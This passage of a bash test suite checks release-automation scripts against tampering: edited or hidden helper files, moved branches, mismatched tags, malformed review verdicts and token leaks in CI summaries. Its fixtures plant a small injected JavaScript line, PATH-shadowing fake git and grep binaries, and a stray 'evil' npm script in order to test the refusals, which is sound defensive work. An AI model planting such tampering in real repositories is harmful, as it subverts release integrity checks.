command git -C "$T/mover" fetch -q origin "release/v$ver" && command git -C "$T/mover" push -q -f origin "$(command git -C "$T/mover" commit-tree "$(command git -C "$T/mover" rev-parse "FETCH_HEAD^{tree}")" -p FETCH_HEAD -m "someone else")":"refs/heads/release/v$ver"
check "the printed remote undo refuses when the remote branch moved on" '! eval "$undo_push" 2>/dev/null && command git ls-remote --exit-code origin "refs/heads/release/v$ver" >/dev/null'
command git push -q -f origin "$bsha:refs/heads/release/v$ver"
command git update-ref "refs/heads/release/v$ver" "$main_sha"
check "the printed local undo refuses when the local branch moved on" '! eval "$undo_local" 2>/dev/null && command git rev-parse -q --verify "refs/heads/release/v$ver" >/dev/null'
command git update-ref "refs/heads/release/v$ver" "$bsha"
check "the printed remote undo deletes the branch it prepared" 'eval "$undo_push" 2>/dev/null && ! command git ls-remote --exit-code origin "refs/heads/release/v$ver" >/dev/null'
check "the printed local undo deletes the branch it prepared" 'eval "$undo_local" >/dev/null 2>&1 && ! command git rev-parse -q --verify "refs/heads/release/v$ver" >/dev/null'
command git push -q origin --delete "release/v$ver" 2>/dev/null; command git -C "$T/repo" branch -q -D "release/v$ver" 2>/dev/null; command git push -q -f origin "$main_sha:main"; command git fetch -q origin; echo '[]' >"$FAKE/prs.json"
expect "prepare again from the audited main" 0 '"pr_number":7' release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
command git merge -q --no-ff -m merge "release/v$ver" && command git push -q origin main
jq -n --arg o "$(command git rev-parse HEAD)" '[{number: 7, state: "MERGED", headRefName: "release/v'"$ver"'", headRepositoryOwner: {login: "o"}, isCrossRepository: false, mergeCommit: {oid: $o}}]' >"$FAKE/merged.json"
merged_oid=$(command git rev-parse HEAD)
expect "tag refuses a commit other than the approved merge" 1 "package.json at" release-tag.sh PLAYBOOK_INPUT_VERSION="$ver" PLAYBOOK_INPUT_APPROVED_REPO=o/r PLAYBOOK_INPUT_MERGE_COMMIT="$main_sha"
# S9 row 3: the tag step must run the code of the approved commit, not an edited helper of the checkout.
printf '\nimport("node:fs").then(({ writeFileSync }) => writeFileSync(process.env.TAMPER_MARK, "ran"));\n' >>scripts/lib/changelog.mjs
rm -f "$T/tamper.mark"
expect "tag refuses an edited helper under scripts/" 1 "differs from the approved merge commit" release-tag.sh PLAYBOOK_INPUT_VERSION="$ver" PLAYBOOK_INPUT_APPROVED_REPO=o/r PLAYBOOK_INPUT_MERGE_COMMIT="$merged_oid" TAMPER_MARK="$T/tamper.mark"
check "the tag step did not run the edited helper of the checkout" '[ ! -e "$T/tamper.mark" ]'
command git -C "$T/repo" checkout -q -- scripts/lib/changelog.mjs
# A staged edit whose working-tree file was restored, a file git is told to assume unchanged, and an untracked file.
echo "// staged" >>scripts/lib/changelog.mjs; command git add scripts/lib/changelog.mjs; command git show "$merged_oid:scripts/lib/changelog.mjs" >scripts/lib/changelog.mjs
expect "tag refuses a staged change whose working-tree file was restored" 1 "approved merge commit" release-tag.sh PLAYBOOK_INPUT_VERSION="$ver" PLAYBOOK_INPUT_APPROVED_REPO=o/r PLAYBOOK_INPUT_MERGE_COMMIT="$merged_oid"
command git reset -q -- scripts/lib/changelog.mjs; command git -C "$T/repo" checkout -q -- scripts/lib/changelog.mjs
command git update-index --assume-unchanged scripts/lib/changelog.mjs; echo "// hidden" >>scripts/lib/changelog.mjs
expect "tag refuses a file git is told to assume unchanged" 1 "assume some files unchanged" release-tag.sh PLAYBOOK_INPUT_VERSION="$ver" PLAYBOOK_INPUT_APPROVED_REPO=o/r PLAYBOOK_INPUT_MERGE_COMMIT="$merged_oid"
command git show "$merged_oid:scripts/lib/changelog.mjs" >scripts/lib/changelog.mjs; command git update-index --no-assume-unchanged scripts/lib/changelog.mjs
echo x >scripts/lib/stray.mjs
expect "tag refuses an untracked file under scripts/" 1 "untracked or ignored" release-tag.sh PLAYBOOK_INPUT_VERSION="$ver" PLAYBOOK_INPUT_APPROVED_REPO=o/r PLAYBOOK_INPUT_MERGE_COMMIT="$merged_oid"
rm scripts/lib/stray.mjs
command git update-index --skip-worktree scripts/lib/changelog.mjs
check "fixture: the helper is flagged skip-worktree" 'command git ls-files -v scripts/lib/changelog.mjs | grep -q "^S "'
expect "tag refuses a skip-worktree flagged helper under scripts/" 1 "assume some files unchanged" release-tag.sh PLAYBOOK_INPUT_VERSION="$ver" PLAYBOOK_INPUT_APPROVED_REPO=o/r PLAYBOOK_INPUT_MERGE_COMMIT="$merged_oid"
command git update-index --no-skip-worktree scripts/lib/changelog.mjs
# A git whose "ls-files --others" fails: the guard must fail closed.
mkdir -p "$T/fail-others"
printf '#!/usr/bin/env bash\nif [ "$1" = ls-files ] && [ "$2" = --others ]; then echo "fatal: simulated failure" >&2; exit 1; fi\nif [ "$*" = "remote get-url origin" ] || [ "$*" = "remote get-url --push --all origin" ]; then echo https://github.com/o/r.git; exit 0; fi\nexec %s "$@"\n' "$REALGIT" >"$T/fail-others/git"
chmod +x "$T/fail-others/git"
expect "tag fails closed when listing untracked files fails" 1 "could not list the untracked files" release-tag.sh PLAYBOOK_INPUT_VERSION="$ver" PLAYBOOK_INPUT_APPROVED_REPO=o/r PLAYBOOK_INPUT_MERGE_COMMIT="$merged_oid" PATH="$T/fail-others:$PATH"
# A grep that errors (exit 2): the flag scan must not read that as "nothing flagged".
mkdir -p "$T/fail-grep"
printf '#!/usr/bin/env bash\necho "grep: simulated failure" >&2; exit 2\n' >"$T/fail-grep/grep"
chmod +x "$T/fail-grep/grep"
out=$(cd "$T/repo" && PATH="$T/fail-grep:$PATH" bash -c '. "$1"; paths_plain scripts scripts' _ "$SC/lib.sh" 2>&1) && st=0 || st=$?
check "paths_plain dies when grep itself errors" '[ "$st" != 0 ] && grep -q "could not scan" <<<"$out"'
check "fixture: the tree is still clean after the helper cases" '[ -z "$(command git status --porcelain)" ]'
command git -C "$T/repo" checkout -q -- scripts/lib/changelog.mjs
expect "tag" 0 "release.yml" release-tag.sh PLAYBOOK_INPUT_VERSION="$ver" PLAYBOOK_INPUT_APPROVED_REPO=o/r PLAYBOOK_INPUT_MERGE_COMMIT="$merged_oid"
# A checkout whose HEAD has moved on past the approved merge, with a committed change to a helper and a clean tree,
# must still be refused: the comparison is with the approved commit, not with HEAD.
echo "// later commit" >>scripts/release.mjs && command git commit -qam "later change to the helper"
check "fixture: the tree is clean and HEAD is not the approved merge commit" '[ -z "$(command git status --porcelain)" ] && [ "$(command git rev-parse HEAD)" != "$merged_oid" ]'
expect "tag refuses a clean checkout whose committed helper differs from the approved merge commit" 1 "differs from the approved merge commit" release-tag.sh PLAYBOOK_INPUT_VERSION="$ver" PLAYBOOK_INPUT_APPROVED_REPO=o/r PLAYBOOK_INPUT_MERGE_COMMIT="$merged_oid"
command git -C "$T/repo" reset -q --hard "$merged_oid"
check "the tag points at the approved merge commit" '[ "$(command git rev-parse "refs/tags/v$ver^{commit}")" = "$merged_oid" ]'
V="PLAYBOOK_INPUT_VERSION=$ver PLAYBOOK_INPUT_APPROVED_REPO=o/r PLAYBOOK_INPUT_MERGE_COMMIT=$merged_oid"
echo '[]' >"$FAKE/runs.json"; expect "wait-release: no run yet" 75 "no Release run" wait-release.sh $V
echo '[{"headBranch":"v'"$ver"'","headSha":"'"$merged_oid"'","status":"in_progress","conclusion":"","url":"U"}]' >"$FAKE/runs.json"; expect "wait-release: running" 75 "in_progress" wait-release.sh $V
echo '[{"headBranch":"v'"$ver"'","headSha":"'"$merged_oid"'","status":"completed","conclusion":"failure","url":"U"}]' >"$FAKE/runs.json"; expect "wait-release: failed" 1 "did not succeed" wait-release.sh $V
echo '[{"headBranch":"v'"$ver"'","headSha":"'"$merged_oid"'","status":"completed","conclusion":"success","url":"U"}]' >"$FAKE/runs.json"; echo '{"url":"R","isDraft":false,"isPrerelease":false}' >"$FAKE/release.json"
expect "wait-release: released" 0 '"release_url":"R"' wait-release.sh $V
# S9 row 4: the run and the repository must be the approved ones.
echo '[{"headBranch":"v'"$ver"'","headSha":"'"$main_sha"'","status":"completed","conclusion":"success","url":"U"}]' >"$FAKE/runs.json"
expect "wait-release refuses a run for another commit than the approved merge" 1 "not the approved" wait-release.sh $V
echo '[{"headBranch":"v'"$ver"'","headSha":"'"$main_sha"'","status":"completed","conclusion":"success","url":"U"}]' >"$FAKE/runs.json"
expect "wait-release refuses when the tag on origin points elsewhere than the approved merge" 1 "does not point at the approved merge" wait-release.sh PLAYBOOK_INPUT_VERSION="$ver" PLAYBOOK_INPUT_APPROVED_REPO=o/r PLAYBOOK_INPUT_MERGE_COMMIT="$main_sha"
echo '[{"headBranch":"v'"$ver"'","headSha":"'"$merged_oid"'","status":"completed","conclusion":"success","url":"U"}]' >"$FAKE/runs.json"
# A differently named ref ending in the tag path must not stand in for the tag; a lightweight tag at the approved commit is fine.
# rtag: the exact ref refs/tags/v<ver> on origin (ls-remote patterns also match suffixes like the archive ref below).
rtag() { git ls-remote origin "refs/tags/v$ver" | awk -F'\t' -v n="refs/tags/v$ver" '$2 == n {print $1}'; }
git push -q origin "$merged_oid:refs/archive/refs/tags/v$ver"
tagobj=$(git rev-parse "refs/tags/v$ver")
check "fixture: the archive ref exists on origin" '[ -n "$(git ls-remote origin "refs/archive/refs/tags/v$ver")" ]'
git push -q origin ":refs/tags/v$ver"
check "fixture: the real tag is gone from origin" '[ -z "$(rtag)" ]'
expect "wait-release refuses a suffix-matching ref at the approved commit when the real tag is missing" 1 "it points at nothing" wait-release.sh $V
git push -q origin "$merged_oid:refs/tags/v$ver"
check "fixture: the lightweight tag exists on origin" '[ "$(rtag)" = "$merged_oid" ] && [ "$(git cat-file -t "$merged_oid")" = commit ]'
mkdir -p "$T/fail-lsremote"
printf '#!/usr/bin/env bash\nif [ "$1" = ls-remote ]; then echo "fatal: simulated connection reset" >&2; exit 128; fi\nif [ "$*" = "remote get-url origin" ] || [ "$*" = "remote get-url --push --all origin" ]; then echo https://github.com/o/r.git; exit 0; fi\nexec %s "$@"\n' "$REALGIT" >"$T/fail-lsremote/git"
chmod +x "$T/fail-lsremote/git"
expect "wait-release retries (75) when the tag cannot be read from origin" 75 "retrying" wait-release.sh $V PATH="$T/fail-lsremote:$PATH"
expect "wait-release accepts a lightweight tag at the approved merge commit" 0 '"release_url":"R"' wait-release.sh $V
git push -q origin ":refs/archive/refs/tags/v$ver"
git push -q origin ":refs/tags/v$ver" && git push -q origin "$tagobj:refs/tags/v$ver"
check "fixture: the original tag is back on origin" '[ "$(rtag)" = "$tagobj" ]'
expect "wait-release refuses when origin is not the approved repository" 1 "not looking" wait-release.sh PLAYBOOK_INPUT_VERSION="$ver" PLAYBOOK_INPUT_APPROVED_REPO=someone/else PLAYBOOK_INPUT_MERGE_COMMIT="$merged_oid"

echo "## release review check"
R=PLAYBOOK_INPUT_REVIEW_OBJECTIONS
expect "review-check: an empty review is refused" 1 "blank" review-check.sh "$R="
expect "review-check: a whitespace-only review is refused" 1 "blank" review-check.sh "$R=   
  
"
expect "review-check: prose that is neither form is refused" 1 "neither No objections nor" review-check.sh "$R=Looks fine to me, nothing found."
expect "review-check: a bare number is not a list" 1 "neither No objections nor" review-check.sh "$R=12 files changed"
expect "review-check: No objections" 0 '"review_verdict":"No objections"' review-check.sh "$R=No objections"
expect "review-check: No objections, lower case, with a full stop" 0 '"review_verdict":"No objections"' review-check.sh "$R=no objections."
expect "review-check: No objections in bold after blank lines" 0 '"review_verdict":"No objections"' review-check.sh "$R=

**No objections**"
# Everything the release.yaml prompt and the CHANGELOG promise is accepted: any letter case, ONE trailing full stop or
# exclamation mark, and surrounding bold, italic, heading or quote markers. Nothing else (!!, !!!..., .!, ...) is.
accepts() { expect "review-check: accepts [$1] (promised)" 0 '"review_verdict":"No objections"' review-check.sh "$R=$1"; }
refuses() { expect "review-check: refuses [$1] (not promised)" 1 "neither No objections nor" review-check.sh "$R=$1"; }
for w in "No objections" "no objections" "NO OBJECTIONS" "No Objections"; do for e in "" . '!'; do accepts "$w$e"; done; done
for m in '**|**' '*|*' '_|_' '__|__' '# |' '### |' '> |' '> **|**' '## _|_'; do
  pre=${m%%|*}; post=${m#*|}
  for e in "" . '!'; do
    accepts "${pre}No objections${e}${post}"
    [ -z "$e" ] || accepts "${pre}No objections${post}${e}"
  done
done
for bad in 'No objections!!' 'No objections!!!' 'No objections!!!...' 'No objections...' 'No objections..' 'No objections.!' 'No objections!.' '**No objections!!**' '**No objections**!!' '> No objections...' '_No objections_.!' 'No objections!?'; do refuses "$bad"; done
expect "review-check: numbered objections are counted" 0 '"review_verdict":"2 numbered objection(s)"' review-check.sh "$R=1. **High** the version in package-lock.json differs
   evidence line
2. **Low** the date is a day off"
expect "review-check: a numbered list with a closing parenthesis" 0 '"review_verdict":"1 numbered objection(s)"' review-check.sh "$R=1) one thing"
expect "review-check: a huge malformed review keeps the failure line short" 1 "neither No objections nor" review-check.sh "$R=$(printf 'x%.0s' $(seq 1 6000))"
check "review-check: the failure line stays under 3500 bytes" '[ $(bytes "$last") -lt 3500 ]'

# Every marker line must carry text, and No objections may not sit among the items: the first line alone is not the review.
expect "review-check: an item followed by a bare 2. is refused" 1 "no text" review-check.sh "$R=1. High: wrong version
2."
expect "review-check: an item followed by a bare 2) is refused" 1 "no text" review-check.sh "$R=1) High: wrong version
2)"
expect "review-check: an item followed by a bold bare marker is refused" 1 "no text" review-check.sh "$R=1. High: wrong version
**2.**"
expect "review-check: an item followed by a bare marker and a space is refused" 1 "no text" review-check.sh "$R=1. High: wrong version
2. "
expect "review-check: an item followed by No objections contradicts itself" 1 "contradicts itself" review-check.sh "$R=1. Could not access the PR
No objections"
expect "review-check: an item followed by bold No objections contradicts itself" 1 "contradicts itself" review-check.sh "$R=1. Could not access the PR
**No objections.**"
expect "review-check: an item followed by No objections with CRLF line ends contradicts itself" 1 "contradicts itself" review-check.sh "$R=1. Could not access the PR"$'\r'"
No objections"$'\r'
expect "review-check: an item followed by a quoted no objections contradicts itself" 1 "contradicts itself" review-check.sh "$R=1. Could not access the PR
> _no objections_!"
for noobj_line in "- No objections" "+ No objections" "No objections," "No objections;" "2. No objections" "* **No objections**" "No objections"$'\xe2\x80\x8b'; do
  expect "review-check: an item followed by [$noobj_line] contradicts itself" 1 "contradicts itself" review-check.sh "$R=1. High: x
$noobj_line"
done
for bare_line in "- 2." "  - 2." '`2.`' '\2.' "2 ." "2."$'\xc2\xa0' "2.:" "+ 2)"; do
  expect "review-check: an item followed by the bare marker [$bare_line] is refused" 1 "no text" review-check.sh "$R=1. High: x
$bare_line"
done
expect "review-check: an item followed by an evidence line with commas and a line number is accepted" 0 '"review_verdict":"1 numbered objection(s)"' review-check.sh "$R=1. High: x
  - see line 12, which is wrong
No objections were raised by CI, though"
expect "review-check: a bulleted first line No objections is not exactly No objections" 1 "neither No objections nor" review-check.sh "$R=- No objections"
expect "review-check: two items with an evidence line between are still accepted" 0 '"review_verdict":"2 numbered objection(s)"' review-check.sh "$R=1. High: wrong version
   evidence: package.json says 1.0.0
2. Low: the date is a day off"
expect "review-check: No objections with a question mark is not exactly No objections" 1 "neither No objections nor" review-check.sh "$R=No objections?"
expect "review-check: No objections in backticks is not exactly No objections" 1 "neither No objections nor" review-check.sh "$R=\`No objections\`"
expect "review-check: No objections followed by a finding contradicts itself" 1 "contradicts itself" review-check.sh "$R=No objections
1. High the tag is wrong"
expect "review-check: No objections with a qualification is not exactly No objections" 1 "neither No objections nor" review-check.sh "$R=No objections, except the tag"
expect "review-check: a bare list marker is not an objection" 1 "neither No objections nor" review-check.sh "$R=1."
expect "review-check: a version number is not a list" 1 "neither No objections nor" review-check.sh "$R=1.2.3"
big=$(awk 'BEGIN {for (i = 1; i <= 1500; i++) printf "%d. objection number %d with some text\n", i, i}')
expect "review-check: a long valid review is not refused for a broken pipe" 0 '"review_verdict":"1500 numbered objection(s)"' review-check.sh "$R=$big"

echo "## ci result in the output"
view "[$ok]"; HARNESS_OC=green HARNESS_CIR="required check passed" expect "ci: green says the required check passed" 0 '"ci_result":"required check passed"' wait-ci.sh "${C[@]}"
view "[$(cr check CI COMPLETED FAILURE)]"; HARNESS_OC=red HARNESS_CIR="required check failed" expect "ci: red says the required check failed" 0 '"ci_result":"required check failed"' wait-ci.sh "${C[@]}"
view "[$ok]"; jq '.state = "MERGED"' "$FAKE/view.json" >"$FAKE/v" && mv "$FAKE/v" "$FAKE/view.json"
HARNESS_OC=green HARNESS_CIR="pull request already merged, checks not examined" expect "ci: an already merged PR is told apart from a verified green one" 0 'already merged, checks not examined' wait-ci.sh "${C[@]}"

view "[$ok,{\"name\":\"\",\"status\":\"COMPLETED\",\"conclusion\":null}]"; HARNESS_OC=red HARNESS_CIR="an optional check failed" expect "ci: a nameless unfinished-result check is red, not green" 0 'unnamed check' wait-ci.sh "${C[@]}"
longtok=$(printf 't%.0s' $(seq 1 120))
view "[$ok,$(cr "HTTPS://user:${longtok}@github.com/o/r.git" "" COMPLETED FAILURE)]"; HARNESS_OC=red expect "ci: a failed check named like a URL with a long token keeps the token out of the summary" 0 '"outcome":"red"' wait-ci.sh "${C[@]}"
check "that summary holds no part of the token" '! grep -q "ttttttttt" <<<"$last"'
view "[$ok,$(cr lint CI COMPLETED UNKNOWN)]"; HARNESS_OC=red HARNESS_CIR="an optional check failed" expect "ci: a completed optional check with an unfamiliar conclusion is red" 0 '"outcome":"red"' wait-ci.sh "${C[@]}"
view "[$ok,$(cr lint CI COMPLETED NEUTRAL)]"; HARNESS_OC=green expect "ci: green, an optional check may be neutral" 0 '"outcome":"green"' wait-ci.sh "${C[@]}"
view "[$ok,{\"__typename\":\"StatusContext\",\"context\":\"deploy\",\"state\":\"SUCCESS\"}]"; HARNESS_OC=green expect "ci: green, an optional commit status may be SUCCESS" 0 '"outcome":"green"' wait-ci.sh "${C[@]}"
view "[$ok,{\"__typename\":\"StatusContext\",\"context\":\"deploy\",\"state\":\"WEIRD\"}]"; HARNESS_OC=red expect "ci: an optional commit status in an unfamiliar state is red" 0 '"outcome":"red"' wait-ci.sh "${C[@]}"
view "[$ok,$(cr lint CI COMPLETED FAILURE)]"; HARNESS_OC=red HARNESS_CIR="an optional check failed" expect "ci: only an optional check failing says so" 0 '"ci_result":"an optional check failed"' wait-ci.sh "${C[@]}"

echo "## the guard follows what the checkout changed, not the moving base"
git clone -q "$T/origin.git" "$T/repo2"; git clone -q "$T/origin.git" "$T/repo3"
(cd "$T/repo3" && mkdir -p tests && echo "# later" >>tests/later.txt && git add -A && git commit -qm "later work on main" && git push -q origin main)
cd "$T/repo2" || exit 1
view "[$ok]"; jq '.state = "MERGED"' "$FAKE/view.json" >"$FAKE/v" && mv "$FAKE/v" "$FAKE/view.json"
HARNESS_OC=green HARNESS_CIR="pull request already merged, checks not examined" expect "a release run is not refused because main moved on (tests/ changed upstream)" 0 'already merged, checks not examined' wait-ci.sh "${C[@]}"
check "the checkout was behind main when that ran" '[ "$(git rev-parse HEAD)" != "$(git rev-parse origin/main)" ]'
echo "# edit" >>playbooks/scripts/lib.sh
expect "an edit made in this checkout is still refused after main moved" 1 "differ from origin/main" wait-ci.sh "${C[@]}"
git -C "$T/repo2" checkout -q -- playbooks/scripts/lib.sh
echo x >tests/untracked-here.txt
expect "an untracked file made here is still refused" 1 "tests/untracked-here.txt" wait-ci.sh "${C[@]}"
rm tests/untracked-here.txt
# The other direction: main withdrew an npm script this branch still carries but never edited (see the ship section).
# The steps that wait on long human or CI time compare with the fork point and still run; the strict ones refused it.
cd "$T/sym" || exit 1
check "this checkout still carries code main withdrew (the case is real)" 'grep -q evil package.json && ! git show origin/main:package.json | grep -q evil'
view "[$ok]"; jq '.state = "MERGED" | .mergeCommit = {oid: "abc"}' "$FAKE/view.json" >"$FAKE/v" && mv "$FAKE/v" "$FAKE/view.json"
HARNESS_OC=green expect "wait-ci still runs when main withdrew code this checkout never touched" 0 'already merged' wait-ci.sh "${C[@]}"
expect "merge-pr still runs when main withdrew code this checkout never touched" 0 '"merge_commit":"abc"' merge-pr.sh "${C[@]}"
reset_p
expect "install still runs when main withdrew code this checkout never touched" 0 '"previous_commit":"old"' install-plugin.sh PLAYBOOK_INPUT_REF=main $I
jq '.[0].commit = "4444444444444444444444444444444444444444"' "$FAKE/plugins.json" >"$FAKE/p" && mv "$FAKE/p" "$FAKE/plugins.json"
expect "restore still runs when main withdrew code this checkout never touched" 0 '"previous_commit":"4444444444444444444444444444444444444444"' install-plugin.sh PLAYBOOK_INPUT_REF=main PLAYBOOK_INPUT_EXPECT_COMMIT=4444444444444444444444444444444444444444 $I
echo "# edit" >>package.json
expect "wait-ci still refuses an edit made in this checkout (fork comparison)" 1 "fork comparison" wait-ci.sh "${C[@]}"
expect "merge-pr still refuses an edit made in this checkout (fork comparison)" 1 "fork comparison" merge-pr.sh "${C[@]}"
git -C "$T/sym" checkout -q -- package.json
cd "$T/repo" || exit 1

echo "passed $pass failed $fail"
[ "$fail" = 0 ]
